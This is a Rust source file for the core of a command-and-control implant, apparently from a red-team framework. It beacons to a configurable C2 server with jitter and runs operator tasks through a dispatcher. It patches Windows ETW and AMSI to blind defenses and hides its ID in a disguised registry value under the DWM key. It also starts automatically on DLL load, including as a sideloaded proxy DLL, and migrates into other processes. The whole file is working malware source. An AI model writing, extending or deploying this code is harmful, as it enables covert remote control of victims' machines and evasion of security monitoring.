extern crate alloc;
#[macro_use]
extern crate litcrypt2;
use_litcrypt!("SCRAPCODE_XOR_KEY_2024");

mod transport;

#[cfg(windows)]
mod evasion;
#[cfg(windows)]
mod commands;

use shared::profile::MalleableProfile;
use shared::protocol::{Beacon, BeaconResponse, HostInfo, Task, TaskOp, TaskResult};
use rand::Rng;
use uuid::Uuid;

struct Config {
    url: String,
    psk_hex: String,
    sleep_secs: u64,
    jitter: f64,
    user_agent: String,
    kill_date: u64,
    profile: MalleableProfile,
}

impl Config {
    fn from_env_or_defaults() -> Self {
        let profile: MalleableProfile = if let Some(json) = option_env!("C2_PROFILE_DATA") {
            serde_json::from_str(json).unwrap_or_default()
        } else if let Some(name) = option_env!("C2_PROFILE") {
            MalleableProfile::by_name(name).unwrap_or_default()
        } else {
            MalleableProfile::default()
        };

        Self {
            url: option_env!("C2_URL")
                .unwrap_or("https://127.0.0.1:443")
                .to_string(),
            psk_hex: option_env!("C2_KEY")
                .unwrap_or("0000000000000000000000000000000000000000000000000000000000000000")
                .to_string(),
            user_agent: option_env!("C2_UA")
                .unwrap_or("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")
                .to_string(),
            sleep_secs: option_env!("C2_SLEEP")
                .and_then(|s| s.parse().ok())
                .unwrap_or(30),
            jitter: option_env!("C2_JITTER")
                .and_then(|s| s.parse().ok())
                .unwrap_or(0.3),
            kill_date: option_env!("C2_KILL_DATE")
                .and_then(|s| s.parse().ok())
                .unwrap_or(0),
            profile,
        }
    }

    fn is_expired(&self) -> bool {
        if self.kill_date == 0 {
            return false;
        }
        let now = std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap_or_default()
            .as_secs();
        now >= self.kill_date
    }
}

fn process_path_hash() -> u32 {
    let path = std::env::current_exe()
        .map(|p| p.to_string_lossy().to_lowercase())
        .unwrap_or_default();
    let mut h: u32 = 5381;
    for b in path.bytes() {
        h = h.wrapping_mul(33).wrapping_add(b as u32);
    }
    h
}

fn load_or_create_implant_id() -> String {
    let suffix = format!("{:08x}", process_path_hash());

    #[cfg(windows)]
    {
        let val = format!("Composition_{suffix}");
        if let Some(id) = commands::registry::query_value_internal(
            "HKCU",
            r"Software\Microsoft\Windows\DWM",
            &val,
        ) {
            if !id.is_empty() {
                return id;
            }
        }

        let id = Uuid::new_v4().to_string();

        unsafe {
            use windows_sys::Win32::System::Registry::*;
            let mut key: windows_sys::Win32::System::Registry::HKEY = std::ptr::null_mut();
            let path: Vec<u16> = "Software\\Microsoft\\Windows\\DWM\0"
                .encode_utf16()
                .collect();
            let val_name: Vec<u16> = format!("{val}\0").encode_utf16().collect();
            let id_wide: Vec<u16> = format!("{id}\0").encode_utf16().collect();

            if RegOpenKeyExW(HKEY_CURRENT_USER, path.as_ptr(), 0, KEY_WRITE, &mut key) == 0 {
                RegSetValueExW(
                    key,
                    val_name.as_ptr(),
                    0,
                    1,
                    id_wide.as_ptr() as *const u8,
                    (id_wide.len() * 2) as u32,
                );
                RegCloseKey(key);
            }
        }

        id
    }

    #[cfg(not(windows))]
    {
        let path = dirs_fallback(&suffix);
        if let Ok(id) = std::fs::read_to_string(&path) {
            let id = id.trim().to_string();
            if !id.is_empty() {
                return id;
            }
        }
        let id = Uuid::new_v4().to_string();
        let _ = std::fs::create_dir_all(std::path::Path::new(&path).parent().unwrap_or(std::path::Path::new(".")));
        let _ = std::fs::write(&path, &id);
        id
    }
}

#[cfg(not(windows))]
fn dirs_fallback(suffix: &str) -> String {
    let home = std::env::var("HOME").unwrap_or_else(|_| "/tmp".into());
    format!("{home}/.config/.session_{suffix}")
}

pub fn run() {
    let config = Config::from_env_or_defaults();

    #[cfg(all(windows, not(feature = "noevasion")))]
    {
        evasion::etw_amsi::patch_etw();
        evasion::etw_amsi::patch_amsi();
    }

    if config.is_expired() {
        return;
    }

    let implant_id = load_or_create_implant_id();
    let host_info = collect_host_info();

    let transport = match transport::Transport::new(
        &config.url,
        &config.psk_hex,
        &config.user_agent,
        config.profile.clone(),
    ) {
        Some(t) => t,
        None => return,
    };

    let reg_token = option_env!("C2_REG_TOKEN").map(|s| s.to_string());
    let reg_beacon = Beacon::register(implant_id.clone(), host_info, reg_token);
    let mut base_sleep = config.sleep_secs;
    let mut base_jitter = config.jitter;
    let mut sleep_secs = base_sleep;
    let mut jitter = base_jitter;

    let mut pending_results: Vec<TaskResult> = vec![];

    if let Some(resp) = transport.checkin(&reg_beacon) {
        let results = execute_tasks(resp.tasks, &mut base_sleep, &mut base_jitter);
        sleep_secs = base_sleep;
        jitter = base_jitter;
        pending_results.extend(results);
    }

    let mut checkin_count: u32 = 0;
    loop {
        if config.is_expired() {
            return;
        }

        let actual_sleep = jittered_sleep(sleep_secs, jitter);

        #[cfg(windows)]
        evasion::sleep::obfuscated_sleep(actual_sleep);

        #[cfg(not(windows))]
        std::thread::sleep(std::time::Duration::from_millis(actual_sleep));

        checkin_count = checkin_count.wrapping_add(1);

        let beacon = if checkin_count % 30 == 0 {
            let fresh_info = collect_host_info();
            Beacon::register(implant_id.clone(), fresh_info, None)
        } else {
            Beacon::checkin(implant_id.clone(), std::mem::take(&mut pending_results))
        };

        match transport.checkin(&beacon) {
            Some(resp) => {
                let results = execute_tasks(resp.tasks, &mut base_sleep, &mut base_jitter);
                sleep_secs = base_sleep;
                jitter = base_jitter;
                pending_results.extend(results);
            }
            None => {
                sleep_secs = (sleep_secs * 2).min(300);
            }
        }
    }
}

fn execute_tasks(
    tasks: Vec<Task>,
    sleep_secs: &mut u64,
    jitter: &mut f64,
) -> Vec<TaskResult> {
    let mut results = vec![];

    for task in tasks {
        let result = match &task.op {
            TaskOp::SitRep => {
                let info = collect_host_info();
                TaskResult {
                    task_id: task.id.clone(),
                    success: true,
                    output: serde_json::to_string_pretty(&info).unwrap_or_default(),
                }
            }

            TaskOp::Sleep { interval_secs, jitter: j } => {
                *sleep_secs = *interval_secs;
                *jitter = *j;
                TaskResult {
                    task_id: task.id.clone(),
                    success: true,
                    output: format!("sleep set to {}s ±{:.0}%", interval_secs, j * 100.0),
                }
            }

            TaskOp::Exit => {
                #[cfg(windows)]
                commands::selfdestruct::execute();
                #[cfg(not(windows))]
                std::process::exit(0);
            }

            #[cfg(windows)]
            _ => commands::dispatch(&task),

            #[cfg(not(windows))]
            _ => TaskResult {
                task_id: task.id.clone(),
                success: false,
                output: "unsupported".into(),
            },
        };

        results.push(result);
    }

    results
}

fn collect_host_info() -> HostInfo {
    #[cfg(windows)]
    {
        commands::sitrep::collect()
    }

    #[cfg(not(windows))]
    {
        use std::fs;
        let hostname = fs::read_to_string("/etc/hostname")
            .map(|s| s.trim().to_string())
            .unwrap_or_else(|_| "unknown".into());

        HostInfo {
            hostname,
            username: std::env::var("USER").unwrap_or_else(|_| "unknown".into()),
            domain: String::new(),
            os_version: "Linux".into(),
            arch: std::env::consts::ARCH.into(),
            internal_ips: vec![],
            process_name: std::env::current_exe()
                .map(|p| p.display().to_string())
                .unwrap_or_default(),
            pid: std::process::id(),
            integrity: "N/A".into(),
            processes: vec![],
            network_interfaces: vec![],
            av_edr: vec![],
        }
    }
}

fn jittered_sleep(base_secs: u64, jitter: f64) -> u64 {
    let base_ms = base_secs * 1000;
    let jitter_range = (base_ms as f64 * jitter) as u64;
    if jitter_range == 0 {
        return base_ms;
    }
    let mut rng = rand::thread_rng();
    let r1 = rng.gen_range(0..=jitter_range);
    let r2 = rng.gen_range(0..=jitter_range);
    let offset = (r1 + r2) / 2;
    if rng.gen_bool(0.5) {
        base_ms.saturating_add(offset)
    } else {
        base_ms.saturating_sub(offset)
    }
}

#[cfg(windows)]
#[ctor::ctor]
fn _init() {
    #[cfg(feature = "spawnto")]
    {
        let is_spawned = evasion::spawnto::is_spawned_instance();
        if is_spawned {
            if evasion::spawnto::needs_ctor_beacon() {
                std::thread::spawn(|| run());
            }
            return;
        }
        evasion::spawnto::create_spawn_mutex();
        // For proxy DLLs (loaded via app import), Start() is never called.
        // Spawn a delayed thread that checks if Start() handled migration;
        // if not (proxy DLL case), perform it here.
        std::thread::spawn(|| {
            std::thread::sleep(std::time::Duration::from_millis(100));
            if !evasion::spawnto::start_handled() {
                evasion::spawnto::spawn_to();
                // Always run in-process as fallback — inject is fire-and-forget
                // and EDR may silently kill the remote thread after the syscall succeeds.
                run();
            }
        });
        return;
    }

    #[cfg(not(feature = "spawnto"))]
    std::thread::spawn(|| run());
}

#[cfg(windows)]
#[no_mangle]
pub extern "system" fn Start(
    _hwnd: *mut core::ffi::c_void,
    _hinst: *mut core::ffi::c_void,
    _cmd: *const u8,
    _show: i32,
) {
    #[cfg(feature = "spawnto")]
    {
        if evasion::spawnto::is_spawned_instance() && !evasion::spawnto::is_original_process() {
            if !evasion::spawnto::needs_ctor_beacon() {
                run();
            }
            return;
        }
        // Original process: perform spawnto synchronously from Start()
        // so the host process stays alive until migration completes.
        evasion::spawnto::mark_start_handled();
        std::thread::sleep(std::time::Duration::from_millis(100));
        evasion::spawnto::spawn_to();
        run();
        return;
    }

    #[cfg(not(feature = "spawnto"))]
    run();
}
